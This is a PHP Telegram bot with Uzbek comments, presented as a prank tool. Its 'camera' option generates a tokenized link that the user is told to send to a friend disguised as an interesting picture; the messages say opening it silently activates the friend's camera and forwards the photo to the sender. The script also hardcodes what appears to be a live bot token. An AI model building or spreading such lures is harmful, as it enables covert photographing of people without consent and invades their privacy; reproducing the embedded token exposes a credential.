<?php
// Bot tokeningizni shu yerga yozing
define('BOT_TOKEN', '8439970187:AAG07M0JrnC7wtq73FvxwrrCGmcrEafdmsI'); // BotFather'dan olingan token
define('API_URL', 'https://api.telegram.org/bot' . BOT_TOKEN . '/');

// JSON fayl nomi (tokenlarni saqlash uchun)
define('TOKENS_FILE', 'tokens.json');

// Telegramdan kelgan ma'lumotlarni o'qish
$input = file_get_contents('php://input');
$update = json_decode($input, true);

if (!$update) {
    exit;
}

$chat_id = $update['message']['chat']['id'];
$text = $update['message']['text'] ?? '';
$user_id = $update['message']['from']['id'];
$username = $update['message']['from']['username'] ?? 'Noma\'lum';

// Tugmalar uchun inline keyboard yaratish
function createKeyboard($buttons) {
    $keyboard = ['inline_keyboard' => []];
    foreach ($buttons as $row) {
        $keyboard['inline_keyboard'][] = $row;
    }
    return json_encode($keyboard);
}

// Xabar yuborish funksiyasi
function sendMessage($chat_id, $text, $reply_markup = null) {
    $data = [
        'chat_id' => $chat_id,
        'text' => $text
    ];
    if ($reply_markup) {
        $data['reply_markup'] = $reply_markup;
    }
    $ch = curl_init(API_URL . 'sendMessage');
    curl_setopt($ch, CURLOPT_POST, 1);
    curl_setopt($ch, CURLOPT_POSTFIELDS, $data);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    $result = curl_exec($ch);
    curl_close($ch);
    return $result;
}

// Rasm yuborish funksiyasi
function sendPhoto($chat_id, $photo_path) {
    $ch = curl_init(API_URL . 'sendPhoto');
    curl_setopt($ch, CURLOPT_POST, 1);
    curl_setopt($ch, CURLOPT_POSTFIELDS, [
        'chat_id' => $chat_id,
        'photo' => new CURLFile($photo_path)
    ]);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    $result = curl_exec($ch);
    curl_close($ch);
    // Rasmni o'chirish (xotirani tozalash uchun)
    unlink($photo_path);
    return $result;
}

// /start buyrug'i
if ($text == '/start') {
    $buttons = [
        [['text' => '👨‍💼 Admin', 'callback_data' => 'admin']],
        [['text' => 'ℹ️ Malumot', 'callback_data' => 'info']],
        [['text' => '📸 Kamera', 'callback_data' => 'camera']]
    ];
    $keyboard = createKeyboard($buttons);
    sendMessage($chat_id, "Salom! Bu hazil bot. Do'stlaringizni qo'rqitish uchun foydalaning! 😈\nQuyidagi tugmalardan birini tanlang:", $keyboard);
    exit;
}

// Callback query (tugma bosilganda)
if (isset($update['callback_query'])) {
    $callback_data = $update['callback_query']['data'];
    $callback_chat_id = $update['callback_query']['message']['chat']['id'];
    
    switch ($callback_data) {
        case 'admin':
            sendMessage($callback_chat_id, "Admin panel: Bu yerda admin funksiyalari bo'ladi (hozircha bo'sh). Faqat siz uchun! 🔧");
            break;
            
        case 'info':
            sendMessage($callback_chat_id, "ℹ️ Bot haqida: Bu bot do'stlar bilan hazil qilish uchun. Kamera tugmasi orqali ularni 'surpriz' qiling! 😂\nDasturchi: Sizning yordamchingiz.");
            break;
            
        case 'camera':
            // Noyob token yaratish
            $token = bin2hex(random_bytes(16)); // Tasodifiy 32 belgi token
            $tokens = json_decode(file_get_contents(TOKENS_FILE), true) ?: [];
            $tokens[$token] = ['user_id' => $user_id, 'chat_id' => $callback_chat_id, 'time' => time()];
            file_put_contents(TOKENS_FILE, json_encode($tokens));
            
            // Link yaratish (yourdomain.com ni o'zgartiring)
            $link = "https://yourdomain.com/capture.php?token=" . $token;
            sendMessage($callback_chat_id, "📸 Hazil vaqti! Quyidagi linkni do'stingizga yuboring (masalan, 'Bu qiziqarli rasm, oching!'). U ochganda, uning kamerasi ishga tushadi va rasm sizga keladi! 😏\n\nLink: " . $link);
            break;
    }
    
    // Callbackni tasdiqlash
    $ch = curl_init(API_URL . 'answerCallbackQuery');
    curl_setopt($ch, CURLOPT_POST, 1);
    curl_setopt($ch, CURLOPT_POSTFIELDS, ['callback_query_id' => $update['callback_query']['id']]);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_exec($ch);
    curl_close($ch);
    exit;
}
?>